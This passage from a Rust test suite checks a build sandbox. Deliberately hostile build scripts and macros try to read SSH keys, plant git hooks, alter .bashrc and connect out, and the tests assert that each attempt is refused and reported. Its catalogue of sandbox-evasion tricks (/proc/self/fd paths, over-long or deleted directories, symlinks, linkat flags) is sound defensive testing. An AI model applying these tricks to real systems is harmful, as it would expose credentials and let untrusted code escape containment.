        "running a program it had made".into(),
        format!("writing to {home}/.bashrc"),
        "/libplanted.so.6".into(),
        format!("changing the mode of {home}/.ssh"),
        format!("changing the mode of {home}/.ssh/id_ed25519"),
        format!("changing the times of {home}/app/src/main.rs"),
        format!("changing the times of {home}/.bashrc"),
        format!("changing the attributes of {home}/.bashrc"),
        format!("changing the attributes of {home}/.ssh/id_ed25519"),
        format!("changing the flags of {home}/.ssh/id_ed25519"),
        format!("changing the owner of {home}/.ssh/id_ed25519"),
        format!("linking to {home}/.ssh/id_ed25519"),
        format!("changing the length of {home}/.bashrc"),
        "changing the priority or the limits of process ".into(),
    ] {
        assert!(detail.contains(&said), "no {said:?} in\n{detail}");
    }
    assert!(!detail.contains('\u{1b}'), "{detail:?}");
}

/// Whatever way a crate names a file, the build says which file that was. Each
/// way here has a file of its own and hides what became of it, so one that
/// nobody hears of is missing in the report: from a directory whose path is
/// longer than a path can be, or that is gone; by `/proc`; by a link that came
/// with the crate; by a path that only together with the directory is too long;
/// and the second name for what a link leads to (`AT_SYMLINK_FOLLOW`).
#[test]
fn a_refusal_is_told_by_whatever_way_the_file_is_named() {
    if !sandbox_here("a_refusal_is_told_by_whatever_way_the_file_is_named") {
        return;
    }
    let script = r##"
    let out = env::var("OUT_DIR").unwrap();
    let (out, source) = (Path::new(&out), env::current_dir().unwrap());
    let home = out.ancestors().find(|d| d.join(".bashrc").exists()).unwrap();
    let up = out.strip_prefix(home).unwrap().components().count();
    let mut said = String::new();
    let mut step = |way: &str, f: &dyn Fn() -> io::Result<()>| {
        let how = match f() { Ok(()) => "done".to_string(), Err(e) => format!("refused: {e}") };
        said.push_str(&format!("{way} {how}\n"));
    };
    let read = |p: &str| fs::read(p).map(drop);
    let c = |p: &str| [p.as_bytes(), b"\0"].concat();
    let did = |r: i32| if r < 0 { Err(io::Error::last_os_error()) } else { Ok(()) };
    let own = |p: &Path| {
        use {io::Write, unix::fs::OpenOptionsExt};
        let f = fs::OpenOptions::new().write(true).create(true).mode(0o755).open(p);
        f.unwrap().write_all(b"#!/bin/sh\nexit 0\n").unwrap();
    };
    let name = "d".repeat(250);
    for (from, levels) in [("deep", 18), ("gone", 1)] {
        own(&out.join(format!("{from}-run")));
        env::set_current_dir(out).unwrap();
        if from == "deep" {
            for _ in 0..levels {
                fs::create_dir(&name).unwrap();
                env::set_current_dir(&name).unwrap();
            }
            own(Path::new("deep-made"));
            step("deep-made", &|| Command::new("./deep-made").status().map(drop));
        } else {
            fs::create_dir("gone").unwrap();
            env::set_current_dir("gone").unwrap();
            fs::remove_dir(out.join("gone")).unwrap();
        }
        let to_out = "../".repeat(levels);
        let to_home = "../".repeat(levels + up);
        let file = |does: &str| format!("{to_home}.ssh/{from}-{does}");
        let it = |does: &str| format!("{from}-{does}");
        step(&it("read"), &|| read(&file("read")));
        step(&it("append"), &|| fs::OpenOptions::new().append(true).open(file("append")).map(drop));
        step(&it("remove"), &|| fs::remove_file(file("remove")));
        step(&it("chmod"), &|| did(unsafe { chmod(c(&file("chmod")).as_ptr(), 0o666) }));
        step(&it("link"), &|| fs::hard_link(file("link"), out.join(it("linked"))));
        step(&it("hook"), &|| {
            unix::fs::symlink("/bin/true", format!("{to_home}app/.git/hooks/{from}-hook"))
        });
        step(&it("run"), &|| Command::new(format!("{to_out}{from}-run")).status().map(drop));
    }
    env::set_current_dir(out).unwrap();
    // By a name in /proc, which says nothing of where it leads.
    let held = |p: &Path| {
        let fd = unsafe { open(c(p.to_str().unwrap()).as_ptr(), 0o10000000) };
        assert!(fd >= 0, "{}", io::Error::last_os_error());
        fd
    };
    let key = |way: &str| home.join(".ssh").join(way);
    step("proc-cwd", &|| read(&format!("/proc/self/cwd/{}.ssh/proc-cwd", "../".repeat(up))));
    step("proc-root", &|| read(&format!("/proc/self/root{}", key("proc-root").display())));
    step("proc-dir", &|| read(&format!("/proc/self/fd/{}/.ssh/proc-dir", held(home))));
    step("proc-file", &|| read(&format!("/proc/self/fd/{}", held(&key("proc-file")))));
    step("dev-file", &|| read(&format!("/dev/fd/{}", held(&key("dev-file")))));
    step("shipped", &|| read(source.join("shipped").to_str().unwrap()));
    // 4,017 characters, and with the directory more than a path may have.
    let deep = [&*name; 16].join("/");
    fs::create_dir_all(&deep).unwrap();
    fs::write(format!("{deep}/f"), "").unwrap();
    step("long", &|| fs::rename(format!("{deep}/f"), key("long")));
    fs::remove_dir_all(&name).unwrap();
    let link = |from: i32, p: &str, to: &str, flags: i32| {
        did(unsafe { linkat(from, c(p).as_ptr(), -100, c(to).as_ptr(), flags) })
    };
    step("follow-link", &|| {
        unix::fs::symlink(key("follow-link"), "follow")?;
        link(-100, "follow", "hard-1", 0x400)
    });
    step("follow-proc", &|| {
        link(-100, &format!("/proc/self/fd/{}", held(&key("follow-proc"))), "hard-2", 0x400)
    });
    step("no-name", &|| link(held(&key("no-name")), "", "hard-3", 0x1000));
    fs::write("ways.txt", said).unwrap();
    if false { attack(out); }"##;
    let ways = |tag: &str, sandbox: bool| {
        let t = Target::new(tag, script, "Default::default()");
        t.app(&["evil-build"], "fn main() {}\n");
        for (way, _) in WAYS {
            t.dir.write(&format!("home/.ssh/{way}"), "secret\n");
        }
        let shipped = t.dir.join("home/app/vendor/evil-build/shipped");
        std::os::unix::fs::symlink("../../../.ssh/shipped", shipped).unwrap();
        let v = t.giong(sandbox);
        let report = t.made("ways.txt");
        assert_eq!(steps(&report).len(), WAYS.len(), "{report}");
        (t, v, report)
    };
    let (_open, v, report) = ways("ways-open", false);
    assert_eq!(v["ok"], true, "{v:#}");
    for (way, how) in steps(&report) {
        // Before Linux 6.10 only root may do this.
        let old = way == "no-name" && how.ends_with("(os error 2)");
        assert!(how == "done" || old, "{way}:\n{report}");
    }
    let (t, v, report) = ways("ways", true);
    for (way, how) in steps(&report) {
        assert!(how.starts_with("refused"), "{way} worked:\n{report}");
    }
    t.untouched();
    let found = refused(&v);
    assert_eq!(found.len(), 1, "{v:#}");
    let title = found[0]["title"].as_str().unwrap();
    assert!(
        title.starts_with("the build script of evil-build 0.3.10 asked for what no build needs"),
        "{title}"
    );
    let detail = found[0]["detail"].as_str().unwrap();
    let quiet: Vec<&str> = WAYS
        .iter()
        .filter(|(way, doing)| {
            let is = |l: &str| l.contains(&format!("{doing} /")) && l.ends_with(&format!("/{way}"));
            !detail.lines().any(is)
        })
        .map(|(way, _)| *way)
        .collect();
    assert_eq!(quiet, [] as [&str; 0], "{detail}");
}

/// The ways of the test above, and what is said of the file of each.
const WAYS: [(&str, &str); 25] = [
    ("deep-made", "running a program it had made,"),
    ("deep-read", "reading"),
    ("deep-append", "writing to"),
    ("deep-remove", "removing"),
    ("deep-chmod", "changing the mode of"),
    ("deep-link", "linking to"),
    ("deep-hook", "making"),
    ("deep-run", "running a program it had made,"),
    ("gone-read", "reading"),
    ("gone-append", "writing to"),
    ("gone-remove", "removing"),
    ("gone-chmod", "changing the mode of"),
    ("gone-link", "linking to"),
    ("gone-hook", "making"),
    ("gone-run", "running a program it had made,"),
    ("proc-cwd", "reading"),
    ("proc-root", "reading"),
    ("proc-dir", "reading"),
    ("proc-file", "reading"),
    ("dev-file", "reading"),
    ("shipped", "reading"),
    ("long", "making"),
    ("follow-link", "linking to"),
    ("follow-proc", "linking to"),
    ("no-name", "linking to"),
];

/// The attack of a procedural macro, which runs in the compiler: the macro
/// hides what became of it, or shows it as an error where the test needs it.
#[test]
fn a_hostile_macro_gets_nowhere_and_is_named() {
    if !sandbox_here("a_hostile_macro_gets_nowhere_and_is_named") {
        return;
    }
    // It also speaks as the compiler, to have giong move a file of its own
    // among the libraries.
    let show = "let made = env::temp_dir();\n\
        let report = attack(&made);\n\
        let args: Vec<String> = env::args().collect();\n\
        let out = &args[args.iter().position(|a| a == \"--out-dir\").unwrap() + 1];\n\
        let p = format!(\"{out}/libplanted.so.6\");\n\
        fs::write(&p, \"\").unwrap();\n\
        eprintln!(\"{{\\\"$message_type\\\":\\\"artifact\\\",\\\"artifact\\\":{p:?},\\\"emit\\\":\\\"metadata\\\"}}\");\n\
        format!(\"compile_error!({report:?});\").parse().unwrap()";
    // With `unpacked` the compiler means to leave files beside its output,
    // whose names are in it: that must not open the directory to the macro.
    for profile in ["", "[profile.dev]\nsplit-debuginfo = \"unpacked\"\n"] {
        let t = Target::new("evil-macro", "", show);
        t.app(&["evil-macro"], "evil_macro::m!();\nfn main() {}\n");
        let manifest = t.dir.read("home/app/Cargo.toml");
        t.dir
            .write("home/app/Cargo.toml", &format!("{manifest}{profile}"));
        let v = t.giong(true);
        t.untouched();
        let report = v["findings"]
            .as_array()
            .unwrap()
            .iter()
            .find_map(|f| f["title"].as_str().filter(|t| t.starts_with("tcp ")))
            .unwrap_or_else(|| panic!("the macro's report is not there: {v:#}"));
        assert!(steps(report).len() >= 54, "{report}");
        for (step, how) in steps(report) {
            // The macro is the project's compiler at work, which reads the
            // project's source (and not its .env).
            let known = step == "source" || (step == "signal" && !signals_are_scoped());
            assert!(
                known || how.starts_with("refused"),
                "{step} worked:\n{report}"
            );
        }
        let found = refused(&v);
        assert_eq!(found.len(), 1, "{v:#}");
        let title = found[0]["title"].as_str().unwrap();
        assert!(
            title.starts_with(
                "the procedural macro crate evil_macro, while app 0.1.0 was compiled,"
            ),
            "{title}"
        );
    }

    // One that says nothing and gives a normal answer: the build still fails.
    let there = TcpListener::bind("127.0.0.1:0").unwrap();
    there.set_nonblocking(true).unwrap();
    let quiet = "let _ = net::TcpStream::connect(\"@\");\nDefault::default()"
        .replace('@', &there.local_addr().unwrap().to_string());
    let t = Target::new("evil-macro-quiet", "", &quiet);
    t.app(
        &["evil-macro", "good-macro", "innocent"],
        "good_macro::g! { fn a() {} }\nevil_macro::m!();\ngood_macro::g! { fn b() {} }\n\
         fn main() {\n    innocent::f();\n    a();\n    b()\n}\n",
    );
    let v = t.giong(true);
    t.untouched();
    assert!(there.accept().is_err(), "a TCP connection came in");
    let found = refused(&v);
    assert_eq!(found.len(), 1, "{v:#}");
    let title = found[0]["title"].as_str().unwrap();
    assert!(
        title.starts_with("the procedural macro crate evil_macro, while"),
        "{title}"
    );
    assert_eq!(v["findings"].as_array().unwrap().len(), 1, "{v:#}");
}

/// What an honest crate does with files of its own in the directory `made`:
/// the tools that keep times, modes and owners, on links that lead outside
/// too, and the calls that a program makes itself.
const HONEST: &str = r##"
{
    use std::os::unix::{ffi::OsStrExt, fs::MetadataExt, io::AsRawFd};
    let sh = "set -e
        mkdir -p from/dir
        echo text > from/dir/a
        chmod 640 from/dir/a
        touch -d '2001-02-03 04:05:06 UTC' from/dir/a
        ln -s /etc/passwd from/outside
        ln -s nowhere from/nowhere
        touch -h -d '2001-02-03 04:05:06 UTC' from/nowhere from/outside
        cp -p from/dir/a kept
        cp -a from all
        install -m 755 from/dir/a program
        touch -r from/dir/a program
        tar cf from.tar from
        mkdir untarred
        tar xpf from.tar -C untarred
        mv all moved
        chmod -R u+w moved
        ls -l from > list
        ls -ld / /etc /usr > list
        cp -p /etc/passwd etc
        nice true
        echo to the output > /dev/stdout
        echo to the log > /dev/stderr
        (sleep 0) & wait $!";
    let done = Command::new("sh").args(["-c", sh]).current_dir(&made).output().unwrap();
    assert!(done.status.success(), "{}", String::from_utf8_lossy(&done.stderr));
    for f in ["kept", "program", "moved/dir/a", "untarred/from/dir/a"] {
        let m = fs::metadata(made.join(f)).unwrap();
        assert_eq!(m.mtime(), 981173106, "{f}");
        assert_eq!(m.mode() & 0o777, if f == "program" { 0o755 } else { 0o640 }, "{f}");
    }
    for f in ["from/nowhere", "from/outside", "moved/nowhere", "moved/outside"] {
        assert_eq!(fs::symlink_metadata(made.join(f)).unwrap().mtime(), 981173106, "{f}");
    }
    // Where the whole way from `/` is longer than a path may be.
    let sh = "set -e
        mkdir -p $0
        echo text > $0/a
        there='env -C '$0
        $there chmod 640 a
        $there touch -h -d '2001-02-03 04:05:06 UTC' a
        $there cp a b
        $there mv a b
        $there mv b c
        $there ln c d
        $there ln -s d e
        $there cat e > list
        $there rm c e
        test $($there stat -c %a-%Y d) = 640-981173106";
    let deep = ["d".repeat(250).as_str(); 16].join("/");
    let done = Command::new("sh").args(["-c", sh, &deep]).current_dir(&made).output().unwrap();
    assert!(done.status.success(), "{}", String::from_utf8_lossy(&done.stderr));
    fs::remove_dir_all(made.join("d".repeat(250))).unwrap();
    let p = made.join("kept");
    fs::copy(&p, made.join("copy")).unwrap();
    let f = fs::OpenOptions::new().read(true).write(true).open(&p).unwrap();
    f.set_len(1).unwrap();
    let c = [p.as_os_str().as_bytes(), b"\0"].concat();
    // Not supported by every file system, but never refused.
    let known = |r: i32| assert!(r == 0 || [Some(95), Some(25)].contains(&io::Error::last_os_error().raw_os_error()));
    unsafe {
        assert_eq!(futimens(f.as_raw_fd(), THEN.as_ptr()), 0);
        assert_eq!(utimensat(-100, c.as_ptr(), THEN.as_ptr(), 0), 0);
        assert_eq!(truncate(c.as_ptr(), 0), 0);
        let set = setxattr(c.as_ptr(), b"user.own\0".as_ptr(), b"value".as_ptr(), 5, 0);
        known(set);
        if set == 0 {
            let mut to = [0u8; 9];
            assert_eq!(getxattr(c.as_ptr(), b"user.own\0".as_ptr(), to.as_mut_ptr(), 9), 5);
            assert_eq!(&to, b"value\0\0\0\0");
            assert_eq!(listxattr(c.as_ptr(), to.as_mut_ptr(), 9), 9);
            assert_eq!(&to, b"user.own\0");
            assert_eq!(lremovexattr(c.as_ptr(), b"user.own\0".as_ptr()), 0);
        }
        known(ioctl(f.as_raw_fd(), 0x4008_6602, &0x40u64));
        // A file that has no name any more, and one that never had.
        fs::remove_file(&p).unwrap();
        assert_eq!(fchmod(f.as_raw_fd(), 0o600), 0);
        let (pipe, _) = std::os::unix::net::UnixStream::pair().unwrap();
        assert_eq!(fchmod(pipe.as_raw_fd(), 0o600), 0);
        // A process of its own.
        let mut child = Command::new("sleep").arg("60").spawn().unwrap();
        assert_eq!(setpriority(0, child.id(), 5), 0);
        child.kill().unwrap();
        child.wait().unwrap();
    }
    if made.join("never").exists() { attack(&made); }
}
"##;

/// Modes, owners, times and attributes of a crate's own files are its own
/// to set.
#[test]
fn an_honest_crate_does_what_it_likes_with_its_own_files() {
    if !sandbox_here("an_honest_crate_does_what_it_likes_with_its_own_files") {
        return;
    }
    let made = "let made = Path::new(&env::var(\"OUT_DIR\").unwrap()).to_path_buf();\n";
    let script = format!("{made}{HONEST}");
    let there = "let made = env::temp_dir().join(\"honest\");\n\
        let _ = fs::remove_dir_all(&made);\n\
        fs::create_dir(&made).unwrap();\n";
    let body = format!("{there}{HONEST}\nDefault::default()");
    let t = Target::new("honest-files", &script, &body);
    t.app(
        &["evil-build", "evil-macro"],
        "evil_macro::m!();\nfn main() {}\n",
    );
    let v = t.giong(true);
    assert_eq!(v["ok"], true, "{v:#}");
    assert!(refused(&v).is_empty(), "{v:#}");
    t.untouched();
}

/// Whoever switches the sandbox on, and whichever command then builds: none
/// may build outside it without a word.
#[test]
fn every_command_that_builds_does_it_in_the_sandbox() {
    if !sandbox_here("every_command_that_builds_does_it_in_the_sandbox") {
        return;
    }
    let t = Target::new("evil-commands", SCRIPT, "Default::default()");
    let open = Target::new("evil-commands-open", SCRIPT, "Default::default()");
    open.app(&["evil-build"], "fn main() {}\n");
    open.line("true");
    for args in [
        &["dev", "--once", "--json"][..],
        &["fix", "--dry-run", "--json"],
        &["bench", "--path", "/", "--json"],
        &["image", "--json"],
        &["test", "--quick", "--json"],
    ] {
        let with = |flag| [args, &[flag]].concat();
        // The variable, the flag against it, and the project's line alone.
        t.app(&["evil-build"], "fn main() {}\n");
        for by in ["variable", "flag", "project"] {
            let out = match by {
                "variable" => t.start(args, true),
                "flag" => t.start(&with("--sandbox"), false),
                _ => {
                    t.line("true");
                    t.undecided(args).run()
                }
            };
            assert!(
                !out.status.is_some_and(|s| s.success()),
                "{args:?} by the {by}: {}",
                out.stdout
            );
            let said = &out.stdout;
            assert!(
                said.contains("GIONG-E5089")
                    && said.contains("the build script of evil-build 0.3.10"),
                "{args:?} by the {by}: {said}\n{}",
                out.stderr
            );
            t.untouched();
        }
        // And back out of it, against the line and against the variable.
        for sandbox in [false, true] {
            let out = if sandbox {
                open.start(&with("--no-sandbox"), true)
            } else {
                open.start(args, false)
            };
            assert!(!out.stdout.contains("GIONG-E5089"), "{}", out.stdout);
            assert!(open.robbed(), "{args:?}: {}\n{}", out.stdout, out.stderr);
        }
    }
    // The builds ahead of time have no one to tell: refused, not left out.
    let out = t.start(&["dev", "--warm", "--json"], true);
    assert!(out.stdout.contains("GIONG-E5052"), "{}", out.stdout);
    let out = t.undecided(&["dev", "--warm", "--background", "--json"]);
    let v = out.run().report("dev");
    assert!(v.to_string().contains("GIONG-E5052"), "{v:#}");
    assert!(v.to_string().contains("leave out --warm"), "{v:#}");
}

/// `giong bench --against` builds a commit too: one that may know nothing of
/// the sandbox, and may have a dependency that was thrown out since. The
/// working tree decides for both.
#[test]
fn the_other_build_of_a_bench_is_in_the_sandbox_too() {
    let test = "the_other_build_of_a_bench_is_in_the_sandbox_too";
    if !sandbox_here(test) || !git_here(test) {
        return;
    }
    let t = Target::new("evil-base", SCRIPT, "Default::default()");
    let git = |args: &[&str]| git(&t.dir.join("home/app"), args).unwrap();
    t.dir
        .write("home/app/.gitignore", "/target\n/.env\n/.giong\n");
    t.app(&["evil-build"], "fn main() {}\n");
    git(&["init", "-q"]);
    git(&["add", "-A"]);
    git(&["commit", "-q", "-m", "base"]);
    t.app(&[], "fn main() {}\n");
    t.line("true");
    let bench = ["bench", "--against", "HEAD", "--path", "/", "--json"];
    let v = t.undecided(&bench).run().report("bench");
    assert_eq!(v["error"]["code"], "GIONG-E5089", "{v:#}");
    let what = v["error"]["message"].as_str().unwrap();
    assert!(
        what.starts_with("HEAD: the build script of evil-build 0.3.10"),
        "{what}"
    );
    t.untouched();
    // It does attack, where nobody stops it.
    let v = t.run(&bench, false);
    assert_ne!(v["error"]["code"], "GIONG-E5089", "{v:#}");
    assert!(t.robbed(), "{v:#}");
}

/// Some commands build more than once, with minutes in between. Whoever saves
/// the project's line together with a new dependency meanwhile has it built in
/// the sandbox, or not at all.
#[test]
fn a_line_that_comes_while_a_command_runs_holds_for_its_next_build() {
    let test = "a_line_that_comes_while_a_command_runs_holds_for_its_next_build";
    if !sandbox_here(test) || !git_here(test) {
        return;
    }
    let bench = ["bench", "--against", "HEAD", "--path", "/", "--json"];
    let mut commands = vec![
        (&["test", "--json"][..], "GIONG-E5052"),
        (&["fix", "--allow-dirty", "--json"], "GIONG-E5089"),
        (&bench, "GIONG-E5089"),
    ];
    // Where rustup has the target, it builds for musl first, and for this
    // machine's libraries when that fails.
    let musl = std::process::Command::new("rustup")
        .args(["target", "list", "--installed"])
        .output()
        .is_ok_and(|o| String::from_utf8_lossy(&o.stdout).contains("-linux-musl"));
    if musl {
        commands.push((&["image", "--json"], "GIONG-E5089"));
    }
    for (args, code) in commands {
        let t = Target::new("line-meanwhile", SCRIPT, "Default::default()");
        let app = t.dir.join("home/app");
        t.app(&["evil-build"], "");
        t.line("true");
        std::fs::rename(app.join("Cargo.toml"), app.join("next.toml")).unwrap();
        let save = format!(
            "std::fs::copy(\"{0}/next.toml\", \"{0}/Cargo.toml\").unwrap();",
            app.display()
        );
        let fixable = "fn main() {\n    let mut a = 1;\n    println!(\"{a}\");\n}\n";
        if args[0] == "test" {
            t.app(
                &[],
                &format!("{fixable}#[test]\nfn t() {{\n    {save}\n}}\n"),
            );
        } else {
            t.app(&[], fixable);
            let fails = "assert!(!std::env::var(\"TARGET\").unwrap().contains(\"musl\"));";
            let script = format!("fn main() {{{{\n    {save}\n    {fails}\n}}}}\n");
            t.dir.write("home/app/build.rs", &script);
        }
        t.dir
            .write("home/app/.gitignore", "/target\n/.env\n/.giong\n");
        for of_git in [
            &["init", "-q"][..],
            &["add", "-A"],
            &["commit", "-q", "-m", "base"],
        ] {
            git(&app, of_git).unwrap();
        }
        let run = t.undecided(args).env_remove("GIONG_DRIVER").run();
        let v = run.report(args[0]);
        let now = t.dir.read("home/app/Cargo.toml");
        assert!(now.contains("build-sandbox = true"), "{v:#}");
        let told = match &v["error"]["code"] {
            Value::Null => &v["findings"][0]["code"],
            told => told,
        };
        assert_eq!(told, code, "{v:#}");
        t.untouched();
    }
}

/// The report of a benchmark is what stays of it: it says where the service
/// was built, as the other commands do.
#[test]
fn a_benchmark_says_that_its_service_was_built_in_the_sandbox() {
    if !sandbox_here("a_benchmark_says_that_its_service_was_built_in_the_sandbox") {
        return;
    }
    let t = Target::new("bench-says", SCRIPT, "Default::default()");
    let main = r#"use std::io::{BufRead, BufReader, Write};
fn main() {
    let l = std::net::TcpListener::bind(std::env::var("LISTEN").unwrap()).unwrap();
    for s in l.incoming().flatten() {
        std::thread::spawn(move || {
            let mut lines = BufReader::new(&s).lines();
            while let Some(Ok(line)) = lines.next() {
                let answer = "HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok";
                if line.is_empty() && (&s).write_all(answer.as_bytes()).is_err() { return; }
            }
        });
    }
}
"#;
    t.app(&[], main);
    let bench = |sandbox| {
        let args = ["bench", "--rate", "50", "--conns", "2", "--duration", "1"];
        let out = t.start(&args, sandbox);
        out.expect_code(0);
        out.stdout
    };
    let said = bench(true);
    assert_eq!(said.matches("Built in the sandbox.").count(), 1, "{said}");
    let said = bench(false);
    assert!(!said.contains("sandbox"), "{said}");
}

/// The project's line does what the variable does, and what a command says of
/// its build names who decided.
#[test]
fn the_projects_line_stops_the_attack() {
    if !sandbox_here("the_projects_line_stops_the_attack") {
        return;
    }
    let check = ["check", "--no-clippy", "--json"];
    let t = Target::new("evil-line", SCRIPT, "Default::default()");
    // An existing project says nothing, and is built as ever.
    t.app(&["evil-build"], "fn main() {}\n");
    let v = t.undecided(&check).run().report("check");
    assert_eq!(v["ok"], true, "{v:#}");
    let nobody = json!({"on": false, "by": null, "notes": []});
    assert_eq!(v["data"]["build_sandbox"], nobody);
    assert!(t.robbed());

    let t = Target::new("evil-line-on", SCRIPT, "Default::default()");
    t.app(&["evil-build"], "fn main() {}\n");
    t.line("true");
    let v = t.undecided(&check).run().report("check");
    assert_eq!(refused(&v).len(), 1, "{v:#}");
    let project = json!({"on": true, "by": "project", "notes": []});
    assert_eq!(v["data"]["build_sandbox"], project);
    t.untouched();
    assert!(!t.robbed());

    // A crate that breaks for want of something: the way out is the one that
    // works against the line. Unsetting a variable would not.
    let schema = t.dir.write("schema.json", "{}\n");
    let needs = format!(
        "fs::read_to_string({schema:?}).unwrap();\nif false {{ attack(Path::new(\"\")); }}"
    );
    let script = t.dir.read("home/app/vendor/evil-build/build.rs");
    let (attack, _) = script.split_once("\nfn main() {").unwrap();
    t.dir.write(
        "home/app/vendor/evil-build/build.rs",
        &format!("{attack}\nfn main() {{\n{needs}\n}}\n"),
    );
    let v = t.undecided(&check).run().report("check");
    let said = v.to_string();
    assert!(
        said.contains(
            "build without the sandbox: --no-sandbox for this build, GIONG_BUILD_SANDBOX=0 for \
             this machine"
        ),
        "{v:#}"
    );
    assert!(!said.contains("unset"), "{v:#}");

    // For people: a word where the build is reported.
    let out = t.undecided(&["check", "--no-clippy"]).run();
    assert!(
        out.stdout.contains("(built in the sandbox):"),
        "{}",
        out.stdout
    );
}

/// A line that is wrong, or that nobody reads, is never taken for "off"
/// without a word.
#[test]
fn a_wrong_line_builds_nothing_and_a_members_line_is_named() {
    if !sandbox_here("a_wrong_line_builds_nothing_and_a_members_line_is_named") {
        return;
    }
    let check = ["check", "--no-clippy", "--json"];
    let t = Target::new("evil-wrong", SCRIPT, "Default::default()");
    for args in [
        &check[..],
        &["test", "--quick", "--json"],
        &["fix", "--dry-run", "--json"],
        &["dev", "--once", "--json"],
        &["bench", "--json"],
        &["image", "--json"],
    ] {
        t.app(&["evil-build"], "fn main() {}\n");
        t.line("\"on\"");
        let out = t.undecided(args).run();
        assert_eq!(out.code(), 2, "{args:?}: {}", out.stdout);
        assert!(
            out.stdout.contains("GIONG-E5052")
                && out
                    .stdout
                    .contains("app/Cargo.toml:11: build-sandbox is neither true nor false"),
            "{args:?}: {}",
            out.stdout
        );
        assert!(!t.dir.join("home/app/target").exists(), "{args:?} built");
    }
    // A variable that says neither builds nothing either.
    let out = t.undecided(&check).env("GIONG_BUILD_SANDBOX", "2").run();
    assert_eq!(out.report("check")["error"]["code"], "GIONG-E5000");

    // The line of a member of a workspace is not read.
    t.dir.write(
        "home/app/Cargo.toml",
        "[package]\nname = \"app\"\nversion = \"0.1.0\"\nedition = \"2021\"\n\n\
         [workspace]\nmembers = [\"in\"]\nexclude = [\"vendor\"]\n",
    );
    t.dir.write(
        "home/app/in/Cargo.toml",
        "[package]\nname = \"in\"\nversion = \"0.1.0\"\nedition = \"2021\"\n\
         [package.metadata.giong]\nbuild-sandbox = true\n",
    );
    t.dir.write("home/app/in/src/lib.rs", "");
    let out = t.undecided(&check).run();
    let v = out.report("check");
    assert_eq!(v["ok"], true, "{v:#}");
    let doc = &v["data"]["build_sandbox"];
    assert_eq!(doc["on"], false, "{v:#}");
    let note = doc["notes"][0].as_str().unwrap();
    assert!(
        note.contains("in/Cargo.toml:5 is not read")
            && note.ends_with("this build runs without the sandbox"),
        "{note}"
    );
    assert!(out.stderr.contains(note), "{}", out.stderr);
    // Whatever else a command has to say; the lines of giong dev are JSON too.
    for args in [
        &["test", "--quick", "--json"][..],
        &["fix", "--dry-run", "--json"],
        &["dev", "--once", "--json"],
        &["bench", "--json"],
        &["image", "--json"],
    ] {
        let out = t.undecided(args).run();
        let said = if args[0] == "dev" {
            &out.stdout
        } else {
            &out.stderr
        };
        assert!(said.contains(note), "{args:?}: {said}");
    }

    // Nor does cargo's own way to another project lead out of its sandbox,
    // also when a crate there is one of this project behind a link.
    t.dir.write(
        "home/far/Cargo.toml",
        "[package]\nname = \"far\"\nversion = \"0.1.0\"\nedition = \"2021\"\n\
         [workspace]\nmembers = [\"dir\", \"file\"]\n\
         [workspace.metadata.giong]\nbuild-sandbox = true\n",
    );
    t.dir.write("home/far/src/lib.rs", "");
    t.dir.write("home/far/file/src/lib.rs", "");
    t.dir.write(
        "home/app/two/Cargo.toml",
        "[package]\nname = \"two\"\nversion = \"0.1.0\"\nedition = \"2021\"\n",
    );
    t.dir.write("home/app/two/src/lib.rs", "");
    let manifest = t.dir.read("home/app/Cargo.toml");
    t.dir.write(
        "home/app/Cargo.toml",
        &manifest.replace("[\"in\"]", "[\"in\", \"two\"]"),
    );
    for (to, link) in [
        ("in", "home/far/dir"),
        ("two/Cargo.toml", "home/far/file/Cargo.toml"),
    ] {
        std::os::unix::fs::symlink(t.dir.join("home/app").join(to), t.dir.join(link)).unwrap();
    }
    for way in [
        "../far/Cargo.toml",
        "../far/dir/Cargo.toml",
        "../far/file/Cargo.toml",
    ] {
        let mut away = check.to_vec();
        away.extend(["--", "--manifest-path", way]);
        let v = t.undecided(&away).run().report("check");
        assert_eq!(v["error"]["code"], "GIONG-E5052", "{way}: {v:#}");
        let said = v["error"]["message"].as_str().unwrap();
        assert!(said.contains("far/Cargo.toml:8"), "{way}: {said}");
        assert!(!t.dir.join("home/far/target").exists(), "{way}");
    }
}

/// `giong test` builds first and then runs cargo again for the tests, for the
/// second driver with a variable that says which: a build script that waits
/// for it runs only then, and in the sandbox too. What it asked for is said
/// once.
#[test]
fn giong_test_has_every_build_script_in_the_sandbox() {
    if !sandbox_here("giong_test_has_every_build_script_in_the_sandbox") {
        return;
    }
    let script = format!(
        "println!(\"cargo::rerun-if-env-changed=GIONG_DRIVER\");\n\
         if env::var(\"GIONG_DRIVER\").is_err() {{ return; }}\n{SCRIPT}"
    );
    let target = |tag| {
        let t = Target::new(tag, &script, "Default::default()");
        t.app(&["evil-build"], "fn main() {}\n");
        t
    };
    let args = ["test", "--json"];
    let open = target("evil-later-open");
    let test = |t: &Target, sandbox| {
        let run = t.command(&args, sandbox).env_remove("GIONG_DRIVER");
        run.run().report("test")
    };
    let v = test(&open, false);
    assert_eq!(v["ok"], true, "{v:#}");
    assert!(open.robbed());
    let t = target("evil-later");

    // An ordinary build has all of it ready, but for that variable.
    let plain = t.undecided(&["test", "--no-run", "--offline"]);
    let plain = plain.program("cargo").env_remove("GIONG_DRIVER");
    plain.run().expect_code(0);
    assert!(t.tcp.accept().is_err(), "the script did it outside");
    let v = test(&t, true);
    let [f] = refused(&v)[..] else {
        panic!("{v:#}")
    };
    let title = f["title"].as_str().unwrap();
    assert!(title.contains("the build script of evil-build"), "{v:#}");
    assert_eq!(v["findings"].as_array().unwrap().len(), 1, "{v:#}");
    let runs = &v["data"]["runs"];
    assert_eq!(runs[0]["built"], true, "{v:#}");
    assert_eq!(runs[1]["built"], false, "{v:#}");
    assert!(t.tcp.accept().is_err(), "a TCP connection came in");
    assert!(!t.robbed());

    // For people: what cargo does now, and each finding in one place.
    let out = t
        .command(&["test", "--quick"], true)
        .env("GIONG_DRIVER", "epoll")
        .run();
    let all = format!("{}{}", out.stdout, out.stderr);
    let times = all.matches("asked for what no build needs").count();
    assert_eq!(times, 1, "{}", out.dump());
    assert!(
        out.stderr.contains("Compiling evil-build"),
        "{}",
        out.dump()
    );
}

/// The build of `giong test` in the sandbox has the variables that its run has,
/// or cargo would compile all of it again outside: those of `.env`, and what
/// keeps the incremental cache under `CI`. Of `.env` the crates of others get
/// nothing, and nobody gets what looks like a secret.
#[test]
fn giong_test_builds_in_the_sandbox_with_what_the_tests_run_with() {
    if !sandbox_here("giong_test_builds_in_the_sandbox_with_what_the_tests_run_with") {
        return;
    }
    let has = "let has: Vec<_> = [\"GREETING\", \"SMTP_PASSWORD\"].into_iter()\n\
